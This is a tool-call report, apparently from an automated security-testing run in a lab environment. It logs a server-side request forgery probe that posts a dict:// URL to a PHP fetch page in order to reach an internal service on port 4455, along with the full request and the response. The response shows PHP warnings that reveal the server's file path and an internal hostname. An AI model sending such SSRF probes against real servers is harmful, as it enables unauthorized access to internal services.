# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-3-7
- **Identifier**: ssrf_probe_dict_ftp_protocols
- **Call ID**: 3Eyh3gabRUM5YRl1S3x8mMhahzB

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: POST
post-params: url=dict://127.0.0.1:4455/sku_process
redirect-times: 3
show-request: "yes"
timeout: 10
url: http://127.0.0.1:8081/sku_url.php
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:8081/sku_url.php)
[info] request packet (297 bytes):
POST /sku_url.php HTTP/1.1
Host: 127.0.0.1:8081
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Length: 47
Content-Type: application/x-www-form-urlencoded

url=dict%3A%2F%2F127.0.0.1%3A4455%2Fsku_process
[info] remote 127.0.0.1:8081 is open
[info] dns: 254ns, connect: 213.568µs, server: 26.315168ms, total: 27.11296ms
[info] response: HTTP/1.1 200 OK (body size: 976)
[info] request packet [size:297] saved to /home/djx/yakit-projects/temp/http-request-1672055255.txt
[info] response packet [size:1174] saved to /home/djx/yakit-projects/temp/http-response-2470192582.txt
[info] response packet (1174 bytes):
HTTP/1.1 200 OK
Date: Thu, 11 Jun 2026 05:41:59 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 976

<br />
<b>Warning</b>:  file_get_contents(): Unable to find the wrapper &quot;dict&quot; - did you forget to enable it when you configured PHP? in <b>/var/www/html/sku_url.php</b> on line <b>34</b><br />
<br />
<b>Warning</b>:  file_get_contents(dict://skumodel:4455/sku_process): Failed to open stream: No such file or directory in <b>/var/www/html/sku_url.php</b> on line <b>34</b><br />
<!DOCTYPE html>
<html>
<head>
    <title>SKU Model</title>
</head>
<body>
    <h1>SKU Model</h1>
    
    <form method="post" action="">
        <label for="url">Enter URL:</label>
        <input type="text" id="url" name="url" value="dict://127.0.0.1:4455/sku_process" size="100">
        <input type="submit" value="Fetch SKU Model">
    </form>
    <p>Your IP address: 172.18.0.1</p>
    <p>SKU model API: 127.0.0.1:4455</p>
<p><a href="index.php">Back</a></p>
            <h2>Fetched SKU Model</h2>
        <div>
            Failed to fetch URL
        </div>
    

</body>
</html>

``````````

## STDERR

(empty)
